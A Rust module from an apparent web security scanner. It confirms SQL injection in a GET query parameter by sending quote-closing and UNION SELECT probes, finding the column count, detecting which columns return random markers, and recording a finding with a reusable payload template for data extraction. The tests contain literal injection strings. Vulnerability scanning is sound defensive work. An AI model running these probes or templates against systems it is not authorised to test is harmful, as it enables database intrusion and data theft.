//! Operator-requested confirmation that a GET query value controls a SQL
//! `UNION SELECT`: random markers chosen by the scanner must come back in the
//! response through the query result, twice, without the payload being echoed.
//!
//! This is not part of any automatic audit profile. It sends up to
//! `max_probes` requests to one recorded endpoint and reports the closing
//! context, the column count and the columns whose values are returned, so a
//! person or agent can write an extraction query without guessing.
//! The column count is found with `NULL` columns first, because applications
//! often fail on rows whose values have an unexpected type; text and integer
//! markers are then tried together and one column at a time.
//! Limits: GET query values only, at most 20 columns, and databases that
//! require an exact type in every column still need manual work.

use crate::events::NodeEvent;
use crate::scanner::{bounded_text_body, mutate_query_param, sql_error_signature, ActiveScanRequest};
use crate::scanner_dispatch::{ActiveProbeDispatcher, ProbeDispatch};
use serde::{Deserialize, Serialize};
use spidertron_core::attribution::{new_id, now_ms, ActorAttribution};
use spidertron_store::{FindingRecord, ProjectStore};
use std::sync::Arc;
use tokio::sync::broadcast;

pub const SQL_UNION_CHECK_ID: &str = "active.sql_union_marker_extraction";
const MAX_COLUMNS: usize = 20;
const MAX_CANDIDATE_CONTEXTS: usize = 3;
const STRING_CONTEXTS: [&str; 7] = ["'", "')", "'))", "')))", "\"", "\")", "\"))"];
const NUMERIC_CONTEXTS: [&str; 3] = ["", ")", "))"];

#[derive(Debug, Clone, Deserialize)]
pub struct SqlUnionRequest {
    pub project_id: String,
    pub exchange_id: String,
    /// Query parameter name; the first valued one when absent.
    #[serde(default)]
    pub parameter: Option<String>,
    #[serde(default)]
    pub max_probes: Option<usize>,
    pub attribution: ActorAttribution,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum SqlUnionStatus {
    /// Markers came back through a UNION twice.
    Confirmed,
    /// Every context probe behaved the same, so the value does not look like SQL syntax.
    NotSyntaxSensitive,
    /// The value is syntax-sensitive but no marker came back.
    NotConfirmed,
    /// The endpoint or parameter cannot be tested by this check.
    Skipped,
    /// The request budget, scope or pool stopped the check early.
    Incomplete,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SqlUnionReport {
    pub check_id: String,
    pub baseline_exchange_id: String,
    pub parameter: Option<String>,
    pub status: SqlUnionStatus,
    pub reason: String,
    pub probes_sent: usize,
    /// Characters that close the original SQL context, for example `'))`.
    pub context_prefix: Option<String>,
    pub column_count: Option<usize>,
    /// 1-based UNION columns whose value appears in the response.
    pub reflected_columns: Vec<usize>,
    /// Decoded parameter value with `{1}`..`{n}` where column expressions go.
    pub value_template: Option<String>,
    /// The exchange that returned the second set of markers.
    pub example_exchange_id: Option<String>,
    pub probe_exchange_ids: Vec<String>,
    pub finding: Option<FindingRecord>,
}

fn encode(value: &str) -> String {
    let mut out = String::with_capacity(value.len() * 3);
    for byte in value.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'~') {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

/// Three random characters. Markers stay short because applications often cap the length
/// of a search value, and a twenty-column probe has to fit under that cap; two independent
/// tags must both come back before anything is reported.
fn tag() -> String {
    let id = new_id().replace('-', "");
    let letter = (b'g' + id.as_bytes()[0] % 20) as char;
    format!("{letter}{}", &id[1..3])
}

fn marker(tag: &str, column: usize) -> String {
    format!("{tag}{column:02}")
}

/// The decoded value for a UNION probe; `columns` gives each column expression.
pub(crate) fn union_value(head: &str, context: &str, columns: &[String]) -> String {
    format!("{head}{context} UNION SELECT {}-- -", columns.join(","))
}

/// How a UNION column is filled.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Fill {
    Null,
    Int,
    Text,
}

/// One set of random markers: a text tag and a four-digit number for integer columns.
#[derive(Debug, Clone)]
pub(crate) struct Tags {
    pub text: String,
    pub int: u32,
}

impl Tags {
    fn new() -> Self {
        let id = new_id().replace('-', "");
        let int = 1000 + u32::from_str_radix(&id[8..12], 16).unwrap_or(0) % 9000;
        Tags { text: tag(), int }
    }

    /// The value expected back for `column`, and the SQL expression that produces it.
    pub(crate) fn value(&self, fill: Fill, column: usize) -> String {
        match fill {
            Fill::Null => "NULL".into(),
            Fill::Int => format!("{}{column:02}", self.int),
            Fill::Text => marker(&self.text, column),
        }
    }

    pub(crate) fn expression(&self, fill: Fill, column: usize) -> String {
        match fill {
            Fill::Text => format!("'{}'", self.value(fill, column)),
            _ => self.value(fill, column),
        }
    }

    fn all(&self, fill: Fill, count: usize) -> Vec<String> {
        (1..=count).map(|column| self.expression(fill, column)).collect()
    }
}

/// A response that prints the injected SQL back is not a query result.
pub(crate) fn echoes_payload(body: &str) -> bool {
    let lower = body.to_ascii_lowercase();
    ["union select", "union%20select", "union+select"].iter().any(|needle| lower.contains(needle))
}

/// Whether `value` appears in `body` as a whole token, not inside a longer word or number.
pub(crate) fn has_token(body: &str, value: &str) -> bool {
    body.match_indices(value).any(|(at, _)| {
        let before = body[..at].bytes().next_back();
        let after = body[at + value.len()..].bytes().next();
        !before.is_some_and(|byte| byte.is_ascii_alphanumeric()) && !after.is_some_and(|byte| byte.is_ascii_alphanumeric())
    })
}

/// Columns among `columns` whose marker of `tags` is present in `body`.
pub(crate) fn returned_columns(body: &str, tags: &Tags, fill: Fill, columns: &[usize]) -> Vec<usize> {
    if fill == Fill::Null || echoes_payload(body) {
        return Vec::new();
    }
    columns.iter().copied().filter(|column| has_token(body, &tags.value(fill, *column))).collect()
}

fn first_valued_parameter(query: &str) -> Option<(String, String)> {
    query.split('&').filter_map(|part| part.split_once('='))
        .find(|(name, value)| !name.is_empty() && !value.is_empty())
        .map(|(name, value)| (name.to_string(), value.to_string()))
}

pub async fn run_sql_union_confirmation(
    store: Arc<dyn ProjectStore>,
    events: broadcast::Sender<NodeEvent>,
    req: SqlUnionRequest,
) -> Result<SqlUnionReport, String> {
    let base = store
        .get_exchange(&req.project_id, &req.exchange_id)
        .map_err(|error| error.to_string())?
        .ok_or_else(|| format!("exchange {} not found", req.exchange_id))?;
    let max_probes = req.max_probes.unwrap_or(120).clamp(1, 200);
    let mut report = SqlUnionReport {
        check_id: SQL_UNION_CHECK_ID.into(),
        baseline_exchange_id: base.summary.id.clone(),
        parameter: req.parameter.clone(),
        status: SqlUnionStatus::Skipped,
        reason: String::new(),
        probes_sent: 0,
        context_prefix: None,
        column_count: None,
        reflected_columns: Vec::new(),
        value_template: None,
        example_exchange_id: None,
        probe_exchange_ids: Vec::new(),
        finding: None,
    };
    if !base.summary.method.eq_ignore_ascii_case("GET") {
        report.reason = "only recorded GET requests are supported".into();
        return Ok(report);
    }
    let selected = match &req.parameter {
        Some(name) => base.summary.query.split('&').filter_map(|part| part.split_once('='))
            .find(|(candidate, _)| candidate == name)
            .map(|(name, value)| (name.to_string(), value.to_string())),
        None => first_valued_parameter(&base.summary.query),
    };
    let Some((param, original)) = selected else {
        report.reason = "the recorded request has no such query parameter".into();
        return Ok(report);
    };
    report.parameter = Some(param.clone());
    let recorded_status = base.summary.status_code.filter(|status| (200..300).contains(status));

    let scan_request = ActiveScanRequest {
        project_id: req.project_id.clone(),
        exchange_id: req.exchange_id.clone(),
        attribution: req.attribution.clone(),
        allow_state_changing: false,
    };
    let dispatcher = ActiveProbeDispatcher {
        store: Arc::clone(&store),
        events: events.clone(),
        request: &scan_request,
        baseline: &base,
        rate_gate: None,
        cancelled: None,
    };
    // A recorded request that already failed (often the tester's own quote) is replaced by
    // a plain value below, so the check can start from any exchange of the endpoint.
    let original = if recorded_status.is_some() { original } else { "1".to_string() };
    let numeric = !original.is_empty() && original.bytes().all(|byte| byte.is_ascii_digit());
    // A string head that matches nothing keeps original rows out of the result.
    let head = if numeric { original.clone() } else { tag() };
    let contexts: Vec<&str> = if numeric {
        NUMERIC_CONTEXTS.iter().chain(STRING_CONTEXTS.iter()).copied().collect()
    } else {
        STRING_CONTEXTS.to_vec()
    };

    // Sends one probe; Ok(None) means the check has to stop and `report` says why.
    macro_rules! probe {
        ($value:expr) => {{
            if report.probes_sent >= max_probes {
                report.status = SqlUnionStatus::Incomplete;
                report.reason = format!("request budget of {max_probes} exhausted");
                return Ok(report);
            }
            let raw = mutate_query_param(&base.req_raw, &param, &encode(&$value));
            match dispatcher.send(raw).await? {
                ProbeDispatch::Sent(outcome) => {
                    report.probes_sent += 1;
                    report.probe_exchange_ids.push(outcome.exchange.id.clone());
                    let body = bounded_text_body(&outcome.raw_response).unwrap_or_default();
                    (outcome.exchange, body)
                }
                ProbeDispatch::Stopped { reason, outcome, .. } => {
                    if let Some(outcome) = outcome {
                        report.probes_sent += 1;
                        report.probe_exchange_ids.push(outcome.exchange.id);
                    }
                    report.status = SqlUnionStatus::Incomplete;
                    report.reason = reason;
                    return Ok(report);
                }
            }
        }};
    }

    let baseline_status = match recorded_status {
        Some(status) => status,
        None => {
            let (exchange, body) = probe!(original.clone());
            match exchange.status_code.filter(|status| (200..300).contains(status)) {
                Some(status) if sql_error_signature(&body).is_none() => status,
                _ => {
                    report.reason = "neither the recorded response nor a request with a plain value returned a 2xx response".into();
                    return Ok(report);
                }
            }
        }
    };
    let mut candidates = Vec::new();
    let mut failures = 0usize;
    for context in &contexts {
        let (exchange, body) = probe!(format!("{head}{context}-- -"));
        if exchange.status_code == Some(baseline_status) && sql_error_signature(&body).is_none() {
            candidates.push(*context);
        } else {
            failures += 1;
        }
    }
    // A bare numeric value is valid on every target, so it does not count as evidence.
    let informative = candidates.iter().filter(|context| !context.is_empty()).count();
    if failures == 0 {
        report.status = SqlUnionStatus::NotSyntaxSensitive;
        report.reason = "every quote and parenthesis variant returned the baseline status without a database error".into();
        return Ok(report);
    }
    if candidates.is_empty() || (informative == 0 && !numeric) {
        report.status = SqlUnionStatus::NotConfirmed;
        report.reason = "no quote or parenthesis variant closed the context cleanly".into();
        return Ok(report);
    }

    // A digit-only value may sit inside a quoted string, where every unquoted variant is
    // harmless text and "succeeds". A quote variant that closes cleanly while its siblings
    // fail is the stronger evidence, so those are tried first.
    candidates.sort_by_key(|context| !context.contains(['\'', '"']));
    for context in candidates.into_iter().take(MAX_CANDIDATE_CONTEXTS) {
        // 1. Column count. NULL columns first: they fit every column type.
        let plain = Tags::new();
        let mut shape: Option<(usize, Fill)> = None;
        let mut other_failures = Vec::new();
        for count in 1..=MAX_COLUMNS {
            let (exchange, body) = probe!(union_value(&head, context, &plain.all(Fill::Null, count)));
            if exchange.status_code == Some(baseline_status) && sql_error_signature(&body).is_none() {
                shape = Some((count, Fill::Null));
                break;
            }
            if sql_error_signature(&body).is_none() {
                // Not a column-count error: the query may have run and the application
                // failed on the NULL row.
                other_failures.push(count);
            }
        }
        if shape.is_none() {
            'retry: for count in other_failures.into_iter().take(2) {
                for fill in [Fill::Int, Fill::Text] {
                    let (exchange, body) = probe!(union_value(&head, context, &plain.all(fill, count)));
                    if exchange.status_code == Some(baseline_status) && sql_error_signature(&body).is_none() {
                        shape = Some((count, fill));
                        break 'retry;
                    }
                }
            }
        }
        let Some((count, filler)) = shape else { continue };
        let every: Vec<usize> = (1..=count).collect();
        // The value used in a column that is not being tested.
        let rest = |column: usize| match filler {
            Fill::Null => "NULL".to_string(),
            Fill::Int => column.to_string(),
            Fill::Text => "'x'".to_string(),
        };

        // 2. Which columns come back, as text if possible.
        let first = Tags::new();
        let mut kind = Fill::Text;
        let mut returned: Vec<usize> = Vec::new();
        let mut first_exchange = None;
        if filler != Fill::Int {
            let (exchange, body) = probe!(union_value(&head, context, &first.all(Fill::Text, count)));
            if exchange.status_code == Some(baseline_status) {
                returned = returned_columns(&body, &first, Fill::Text, &every);
                first_exchange = Some(exchange);
            }
        }
        if returned.is_empty() && filler != Fill::Text && count > 1 {
            // One text column at a time: another column may only accept its own type.
            for column in 1..=count {
                let columns: Vec<String> = (1..=count)
                    .map(|other| if other == column { first.expression(Fill::Text, other) } else { rest(other) })
                    .collect();
                let (exchange, body) = probe!(union_value(&head, context, &columns));
                if exchange.status_code == Some(baseline_status) && !returned_columns(&body, &first, Fill::Text, &[column]).is_empty() {
                    returned.push(column);
                    first_exchange = Some(exchange);
                }
            }
        }
        if returned.is_empty() && filler != Fill::Text {
            kind = Fill::Int;
            let (exchange, body) = probe!(union_value(&head, context, &first.all(Fill::Int, count)));
            if exchange.status_code == Some(baseline_status) {
                returned = returned_columns(&body, &first, Fill::Int, &every);
                first_exchange = Some(exchange);
            }
        }
        let Some(exchange) = first_exchange.filter(|_| !returned.is_empty()) else { continue };

        // 3. A second, independent set of markers in exactly those columns.
        let second = Tags::new();
        let columns: Vec<String> = (1..=count)
            .map(|column| if returned.contains(&column) { second.expression(kind, column) } else { rest(column) })
            .collect();
        let (confirm, confirm_body) = probe!(union_value(&head, context, &columns));
        let again = returned_columns(&confirm_body, &second, kind, &returned);
        let stale = !returned_columns(&confirm_body, &first, kind, &returned).is_empty();
        let reflected: Vec<usize> = returned.iter().copied().filter(|column| again.contains(column)).collect();
        if confirm.status_code != Some(baseline_status) || reflected.is_empty() || stale {
            continue;
        }

        let placeholders: Vec<String> = (1..=count)
            .map(|column| if reflected.contains(&column) { format!("{{{column}}}") } else { rest(column) })
            .collect();
        let template = union_value(&head, context, &placeholders);
        let accepts = if kind == Fill::Text { "text and numbers" } else { "numbers (text was not returned)" };
        report.status = SqlUnionStatus::Confirmed;
        report.reason = format!("two independent sets of random markers were returned through UNION SELECT; the returned column(s) take {accepts}");
        report.context_prefix = Some(context.to_string());
        report.column_count = Some(count);
        report.reflected_columns = reflected.clone();
        report.value_template = Some(template.clone());
        report.example_exchange_id = Some(confirm.id.clone());
        let columns = reflected.iter().map(usize::to_string).collect::<Vec<_>>().join(", ");
        let record = FindingRecord {
            id: new_id(), project_id: req.project_id.clone(),
            exchange_id: Some(confirm.id.clone()), rule_id: SQL_UNION_CHECK_ID.into(),
            title: "Query parameter controls a SQL UNION SELECT whose values are returned".into(),
            severity: "high".into(), category: "sql_injection".into(), confidence: "high".into(),
            description: format!(
                "Query parameter `{param}` at {}:{}{} accepts `{context}` to close the SQL context and a UNION SELECT with {count} columns. Values placed in column(s) {columns} are returned in the response and take {accepts}. Decoded value template: `{template}`. Replace each `{{n}}` with an expression, leave the other columns as they are, add `FROM <table>` before the comment, and URL-encode the value.",
                base.summary.host, base.summary.port, base.summary.path,
            ),
            evidence: format!(
                "Value template: {template} | returned column(s): {columns} of {count}. Baseline exchange #{} ({}). Probes #{} ({}) and #{} ({}) each returned their own random markers in column(s) {columns} with status {baseline_status}; the SQL text itself was not echoed and the first markers were absent from the second response.",
                base.summary.sequence_num, base.summary.id, exchange.sequence_num, exchange.id, confirm.sequence_num, confirm.id,
            ),
            remediation: "Bind the value as a query parameter instead of concatenating it into SQL text.".into(),
            status: "open".into(), actor_name: req.attribution.actor_name.clone(),
            actor_kind: req.attribution.actor_kind.clone(), task_id: req.attribution.task_id.clone(),
            created_at_ms: now_ms(),
        };
        if let Ok(saved) = store.insert_finding(&record) {
            let _ = events.send(NodeEvent::FindingRecorded(saved.clone()));
            report.finding = Some(saved);
        }
        return Ok(report);
    }
    report.status = SqlUnionStatus::NotConfirmed;
    report.reason = format!("the value is syntax-sensitive, but no UNION SELECT with 1 to {MAX_COLUMNS} columns returned a marker");
    Ok(report)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn probe_values_and_marker_detection() {
        assert_eq!(encode("a')) UNION-- -"), "a%27%29%29%20UNION--%20-");
        let tags = Tags { text: "kq7".into(), int: 4827 };
        let value = union_value("x", "'))", &tags.all(Fill::Text, 2));
        assert_eq!(value, "x')) UNION SELECT 'kq701','kq702'-- -");
        assert_eq!(union_value("1", "", &tags.all(Fill::Int, 2)), "1 UNION SELECT 482701,482702-- -");
        assert_eq!(union_value("1", ")", &tags.all(Fill::Null, 2)), "1) UNION SELECT NULL,NULL-- -");
        assert_eq!(returned_columns("[{\"id\":\"kq701\",\"n\":\"kq703\"}]", &tags, Fill::Text, &[1, 2, 3]), vec![1, 3]);
        assert_eq!(returned_columns("{\"id\":482702,\"n\":1482703}", &tags, Fill::Int, &[1, 2, 3]), vec![2]);
        assert!(returned_columns("nothing NULL", &tags, Fill::Null, &[1]).is_empty());
        // Part of a longer token is not a marker.
        assert!(returned_columns("skq701 kq7020 xkq703x", &tags, Fill::Text, &[1, 2, 3]).is_empty());
        // A page that prints the query back is not a result row.
        for echo in ["bad: x')) UNION SELECT 'kq701','kq702'-- -", "q=UNION%20SELECT%20%27kq701%27",
                     "<b>union select &#39;kq701&#39;</b>", "q=x+union+select+kq701"] {
            assert!(returned_columns(echo, &tags, Fill::Text, &[1, 2]).is_empty(), "{echo}");
        }
        // Twenty columns fit in a 200-character value with the deepest context.
        let longest = union_value(&tag(), "')))", &Tags::new().all(Fill::Text, 20));
        assert!(longest.len() <= 200 && tag().len() == 3 && tag().as_bytes()[0].is_ascii_lowercase(), "{}", longest.len());
        let fresh = Tags::new();
        assert!((1000..10000).contains(&fresh.int));
        assert_eq!(first_valued_parameter("a=&q=x&z=1"), Some(("q".into(), "x".into())));
        assert_ne!(tag(), tag());
    }
}
